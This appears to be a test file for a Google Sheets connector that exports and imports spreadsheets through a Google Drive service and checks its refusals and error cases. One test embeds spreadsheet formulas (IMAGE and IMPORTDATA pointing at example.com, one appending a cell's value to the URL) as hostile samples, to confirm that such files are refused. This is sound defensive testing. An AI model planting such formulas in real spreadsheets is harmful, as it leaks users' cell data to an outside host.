// Downloading a spreadsheet and making one from a file: each checks or makes a Google Sheet
// through the google-drive worker's functions, which stand in here and record what they were asked.
import assert from "node:assert/strict";

import { given, AnswerTooLarge, ServiceRefused } from "connect/service";
import { withConnect } from "connect/testing";
import { QuestionOpen } from "connect/tool-contract";
import { Effect, Layer } from "effect";
import {
  downloadFile,
  getFile,
  createFile,
  readFile,
  uploadFile,
} from "google-drive/contracts";
import { call, implement, serve } from "iii-effect";
import { test } from "vitest";

import {
  createSpreadsheet,
  exportSpreadsheet,
  importSpreadsheet,
  NotOffered,
} from "../src/contracts.ts";
import { functions, ID } from "./harness.ts";

const SHEET = "application/vnd.google-apps.spreadsheet";
const XLSX =
  "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";

// A Google Sheet as google-drive::files::get answers it.
const DETAILS = {
  created_at: "2026-12-01T09:00:00Z",
  description: null,
  drive_id: null,
  editors_can_share: true,
  folder_color: null,
  id: ID,
  locked: false,
  mime_type: SHEET,
  modified_at: "2026-12-08T09:00:00Z",
  name: "Budget",
  owned_by_me: true,
  parents: ["folderA"],
  shared: false,
  shortcut_to: null,
  size: null,
  starred: false,
  trashed: false,
  viewed_at: null,
  viewers_can_copy: true,
  web_link: `https://docs.google.com/spreadsheets/d/${ID}/edit`,
};

const drive = (
  options: {
    blanked?: true;
    plain?: boolean;
    mimeType?: string;
    tooLarge?: boolean;
  } = {}
) => {
  const asked: { id: string; input: unknown }[] = [];
  const stands = serve(
    implement(getFile, (input) =>
      Effect.sync(() => {
        asked.push({ id: getFile.id, input });
        return { ...DETAILS, mime_type: options.mimeType ?? SHEET };
      })
    ),
    implement(downloadFile, (input) => {
      asked.push({ id: downloadFile.id, input });
      return options.tooLarge === true
        ? Effect.fail(
            new AnswerTooLarge({
              bytes: 30_000_000,
              most: 10_485_760,
              service: "google-drive",
            })
          )
        : Effect.succeed({
            ...given({ blanked: options.blanked }),
            base64: "UEsDBA==",
            id: ID,
            mime_type: input.as === "office" ? XLSX : "application/pdf",
            // Drive names an export as the file, without the format's extension.
            name: "Budget",
            size: 4,
          });
    }),
    implement(readFile, (input) =>
      Effect.sync((): typeof readFile.output.Type => {
        asked.push({ id: readFile.id, input });
        return {
          ...given({ blanked: options.blanked }),
          ...(options.plain === true
            ? {
                format: "text",
                left_out: "Later tabs may be missing.",
              }
            : { format: "csv" }),
          id: ID,
          mime_type: SHEET,
          name: "Budget",
          next_char: null,
          text: "item,cost\nTrain,120",
          truncated: false,
        };
      })
    ),
    implement(uploadFile, (input) =>
      Effect.sync(() => {
        asked.push({ id: uploadFile.id, input });
        return {
          ...DETAILS,
          id: "newSheet1",
          mime_type:
            input.convert_to === "spreadsheet" ? SHEET : input.content_type,
          name: input.name ?? "x",
          web_link: null,
        };
      })
    )
  );
  // Google's own API is never asked: everything goes through google-drive.
  const { run, sent } = withConnect(Layer.mergeAll(functions(), stands), {
    body: {},
    status: 500,
  });
  const changes = () => asked.filter((each) => each.id !== getFile.id);
  return { asked, changes, run, sent };
};

test("an export in which something was changed on the way is handed on saying so", async () => {
  for (const blanked of [true, undefined] as const) {
    for (const format of ["xlsx", "pdf", "csv"] as const) {
      const { run } = drive(given({ blanked }));
      // oxlint-disable-next-line no-await-in-loop -- one Drive at a time
      const result = await run(
        call(exportSpreadsheet, { format, spreadsheet_id: ID })
      );
      assert.ok(result._tag === "Success", String(result));
      assert.equal(result.success.blanked, blanked);
    }
  }
});

test("xlsx and pdf come from Drive's download, csv of the first tab from Drive's read", async () => {
  const { changes, run, sent } = drive();
  const xlsx = await run(
    call(exportSpreadsheet, {
      account: "work",
      format: "xlsx",
      spreadsheet_id: ID,
    })
  );
  const pdf = await run(
    call(exportSpreadsheet, { format: "pdf", spreadsheet_id: ID })
  );
  const csv = await run(
    call(exportSpreadsheet, { format: "csv", spreadsheet_id: ID })
  );
  assert.ok(
    xlsx._tag === "Success" && pdf._tag === "Success" && csv._tag === "Success"
  );
  assert.deepEqual(xlsx.success, {
    base64: "UEsDBA==",
    content_type: XLSX,
    file_name: "Budget.xlsx",
  });
  assert.equal(pdf.success.file_name, "Budget.pdf");
  assert.equal(
    Buffer.from(csv.success.base64, "base64").toString("utf-8"),
    "item,cost\nTrain,120"
  );
  assert.equal(csv.success.file_name, "Budget.csv");
  assert.deepEqual(
    changes().map((each) => [each.id, each.input]),
    [
      [downloadFile.id, { account: "work", as: "office", id: ID }],
      [downloadFile.id, { account: "work", as: "pdf", id: ID }],
      [readFile.id, { account: "work", id: ID, max_chars: 2_000_000 }],
    ]
  );
  assert.equal(sent.length, 0);
});

test("one tab, ods, tsv and zipped HTML fail with NotOffered naming the route; too large is AnswerTooLarge", async () => {
  const { changes, run } = drive();
  const results = [
    await run(
      call(exportSpreadsheet, {
        format: "csv",
        sheet_id: 5,
        spreadsheet_id: ID,
      })
    ),
    await run(call(exportSpreadsheet, { format: "ods", spreadsheet_id: ID })),
    await run(call(exportSpreadsheet, { format: "tsv", spreadsheet_id: ID })),
    await run(call(exportSpreadsheet, { format: "zip", spreadsheet_id: ID })),
  ];
  for (const result of results) {
    assert.ok(
      result._tag === "Failure" && result.failure instanceof NotOffered,
      JSON.stringify(result)
    );
  }
  const [oneTab] = results;
  assert.ok(oneTab?._tag === "Failure" && oneTab.failure instanceof NotOffered);
  assert.match(oneTab.failure.route, /docs\.google\.com/u);
  assert.deepEqual(changes(), []);
  const big = await drive({ tooLarge: true }).run(
    call(exportSpreadsheet, { format: "xlsx", spreadsheet_id: ID })
  );
  assert.ok(big._tag === "Failure" && big.failure instanceof AnswerTooLarge);
});

test("an export of something that is not a Google Sheet is refused before downloading", async () => {
  const { changes, run } = drive({ mimeType: XLSX });
  const result = await run(
    call(exportSpreadsheet, { format: "pdf", spreadsheet_id: ID })
  );
  assert.ok(
    result._tag === "Failure" && result.failure instanceof ServiceRefused
  );
  assert.match(result.failure.message, /not a Google Sheet/u);
  assert.deepEqual(changes(), []);
});

test.each(["text/csv", "text/tab-separated-values", XLSX])(
  "a file of type %s becomes a new Google Sheet through Drive's converting upload, which reads it through",
  async (content_type) => {
    const { changes, run } = drive();
    const made = await run(
      call(importSpreadsheet, {
        account: "work",
        base64: "aXRlbSxjb3N0",
        content_type,
        folder_id: "folderB",
        title: "Costs",
      })
    );
    assert.ok(made._tag === "Success");
    assert.deepEqual(made.success, {
      spreadsheet_id: "newSheet1",
      url: "https://docs.google.com/spreadsheets/d/newSheet1/edit",
    });
    assert.deepEqual(changes(), [
      {
        id: uploadFile.id,
        input: {
          account: "work",
          base64: "aXRlbSxjb3N0",
          content_type,
          convert_to: "spreadsheet",
          name: "Costs",
          parent_id: "folderB",
        },
      },
    ]);
  }
);

test("a file Drive does not read through is refused whatever is in it, since a formula in one may fetch an address", async () => {
  const { asked, run } = drive();
  // =IMAGE(…) and =IMPORTDATA(…) in cells, and a defined name that holds one: none of them is
  // looked for, so nothing of the kind has to be found.
  for (const held of [
    '<c r="A1"><f>IMAGE("https://example.com/?x="&amp;B1)</f></c>',
    '<c r="A1"><f>IMPORTDATA("https://example.com/")</f></c>',
    '<definedName name="total">IMAGE("https://example.com/")</definedName>',
    '<c r="A1"><v>1</v></c>',
  ]) {
    for (const content_type of [
      "application/vnd.ms-excel",
      "application/vnd.oasis.opendocument.spreadsheet",
      "text/html",
    ]) {
      // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
      const refused = await run(
        call(importSpreadsheet, {
          base64: Buffer.from(`PK\u0003\u0004${held}`).toString("base64"),
          content_type,
        })
      );
      assert.ok(refused._tag === "Failure");
      assert.match(
        String(refused.failure),
        /google-drive::files::copy-any, which needs the person's approval/u
      );
    }
  }
  assert.deepEqual(asked, []);
});

test("importing into an existing spreadsheet checks it, then fails with NotOffered naming the route", async () => {
  const { changes, run } = drive();
  const result = await run(
    call(importSpreadsheet, {
      base64: "YSxi",
      content_type: "text/csv",
      into: { mode: "new-tab", spreadsheet_id: ID },
    })
  );
  assert.ok(result._tag === "Failure" && result.failure instanceof NotOffered);
  assert.match(result.failure.route, /google-sheets::tabs::copy-any/u);
  assert.deepEqual(changes(), []);
});

test("base64 with line breaks or a data: prefix is refused at input, before anything is sent", async () => {
  const { changes, run } = drive();
  const results = [
    await run(
      call(importSpreadsheet, {
        base64: "aXRlbSxj\nb3N0",
        content_type: "text/csv",
      })
    ),
    await run(
      call(importSpreadsheet, {
        base64: "data:text/csv;base64,YSxi",
        content_type: "text/csv",
      })
    ),
  ];
  for (const result of results) {
    assert.ok(
      result._tag === "Failure" && !(result.failure instanceof NotOffered)
    );
  }
  assert.deepEqual(changes(), []);
});

test("Drive questions reach reads unchanged and writes stop before a request", async () => {
  const question = new QuestionOpen({
    number: "q_0123456789abcdef0123456789abcdef",
    service: "Google Drive",
  });
  const asked: string[] = [];
  const stands = serve(
    implement(getFile, () => {
      asked.push(getFile.id);
      return Effect.fail(question);
    }),
    implement(createFile, () => {
      asked.push(createFile.id);
      return Effect.succeed(DETAILS);
    })
  );
  const { run, sent } = withConnect(
    Layer.mergeAll(functions(), stands),
    { body: {}, status: 500 },
    { account: { agents_use: "tools" } }
  );
  const file = { account: "work", spreadsheet_id: DETAILS.id };
  const changed = await run(
    call(importSpreadsheet, {
      account: "work",
      base64: "YQ==",
      content_type: "text/csv",
      into: { mode: "new-tab", spreadsheet_id: ID },
    })
  );
  const created = await run(call(createSpreadsheet, { title: "Notes" }));
  for (const result of [changed, created]) {
    assert.ok(
      result._tag === "Failure" && result.failure._tag === "ServiceRefused"
    );
    assert.match(result.failure.message, /Google's tools/u);
  }
  assert.deepEqual(asked, []);
  const exported = await run(
    call(exportSpreadsheet, { ...file, format: "csv" })
  );
  assert.ok(exported._tag === "Failure");
  assert.deepEqual(exported.failure, question);
  assert.deepEqual(asked, [getFile.id]);
  assert.deepEqual(sent, []);
});

test("plain text from Drive keeps its warning and does not claim to be CSV", async () => {
  const { run } = drive({ plain: true });
  const result = await run(
    call(exportSpreadsheet, { spreadsheet_id: ID, format: "csv" })
  );
  assert.ok(result._tag === "Success");
  assert.equal(result.success.content_type, "text/plain; charset=utf-8");
  assert.equal(result.success.file_name, "Budget.txt");
  assert.equal(result.success.left_out, "Later tabs may be missing.");
});
